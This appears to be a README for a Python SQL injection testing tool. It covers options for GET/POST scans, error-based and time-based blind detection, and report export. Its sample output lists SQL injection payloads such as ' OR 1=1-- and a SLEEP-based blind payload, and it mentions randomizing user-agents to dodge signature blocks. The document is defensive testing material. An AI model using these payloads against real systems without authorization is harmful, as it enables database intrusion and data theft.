# ⚠️ SQL Injection Testing Tool

This tool is designed to test web applications for SQL injection (SQLi) vulnerabilities for **educational purposes and ethical security testing only**. It supports multiple HTTP methods, customizable target parameters, error-based checks, and time-based blind SQL injection detection.

---

## 📝 Disclaimer

This tool is strictly intended for **educational purposes, defensive verification, and ethical security testing in authorized lab environments** (such as DVWA, PortSwigger Web Security Academy, or local staging servers). Do not use this tool against public websites or systems without explicit prior written authorization. The author assumes no responsibility for misuse or damage.

---

## 🚀 Features

- **Multi-Method Support:** Test via both `GET` and `POST` requests.
- **Custom Parameter Targeting:** Specify any vulnerable parameter name (e.g., `id`, `user`, `search`).
- **Multiple Detection Techniques:**
  - **Error-Based Detection:** Identifies database error disclosures.
  - **Time-Based Blind Detection:** Detects delays using database sleep functions.
- **Concurrent Scanning:** Multi-threaded execution for faster test cycles.
- **JSON Report Export:** Save scan findings directly to a JSON report file for audit and review.
- **Randomized User-Agents:** Avoids simple signature blocks during lab testing.

---

## 🛠️ Installation

1. Ensure you have Python 3.x installed.
2. Install required dependencies:
   ```bash
   pip install requests
   ```

---

## 🖥️ Usage

### Basic GET Request Scan
```bash
python app.py "http://localhost/vulnerable.php?id=1" -p id
```

### POST Request Scan with Custom Timeout and Report Export
```bash
python app.py "http://localhost/login.php" -m POST -p username --post-data "username=admin&password=123" -o report.json
```

### Command-Line Options
| Option | Description |
| :--- | :--- |
| `url` | The target URL to test |
| `-p`, `--param` | Target parameter name to inject (default: `id`) |
| `-m`, `--method` | HTTP Method (`GET` or `POST`, default: `GET`) |
| `--post-data` | POST body parameters string when using POST |
| `-t`, `--timeout` | Request timeout in seconds (default: 7) |
| `-d`, `--delay` | Delay between requests in seconds (default: 0.2) |
| `-o`, `--output` | Save results to a JSON report file |

---

## 📊 Expected Output

### Example Terminal Scan Output
```text
2026-12-13 18:35:00,123 - INFO - Starting SQL Injection scan on http://localhost/vulnerable.php?id=1 (Parameter: 'id', Method: GET)
2026-12-13 18:35:00,456 - INFO - Tested payload: ' OR 1=1-- - - Safe
2026-12-13 18:35:00,789 - WARNING - VULNERABLE Found! Payload: ' OR 1=1-- | Triggered SQL error signature: 'SQL syntax'
2026-12-13 18:35:01,012 - INFO - Tested payload: ' UNION SELECT null, null-- - Safe
2026-12-13 18:35:02,543 - WARNING - VULNERABLE Found! Payload: ' AND (SELECT 1 FROM (SELECT(SLEEP(3)))a)-- | Response delayed by 3.12s (Time-based blind SQLi)
2026-12-13 18:35:02,800 - INFO - Scan report saved to report.json
2026-12-13 18:35:02,805 - WARNING - Scan completed. Total vulnerabilities found: 2
```

### Example JSON Report (`report.json`)
```json
{
    "target": "http://localhost/vulnerable.php?id=1",
    "parameter": "id",
    "method": "GET",
    "vulnerabilities_detected": 2,
    "results": [
        {
            "payload": "' OR 1=1--",
            "type": "error",
            "vulnerable": true,
            "details": "Triggered SQL error signature: 'SQL syntax'"
        },
        {
            "payload": "' AND (SELECT 1 FROM (SELECT(SLEEP(3)))a)--",
            "type": "time",
            "vulnerable": true,
            "details": "Response delayed by 3.12s (Time-based blind SQLi)"
        }
    ]
}
```

---

## 📜 License

Licensed under the MIT License. See the [LICENSE](LICENSE) file for details.
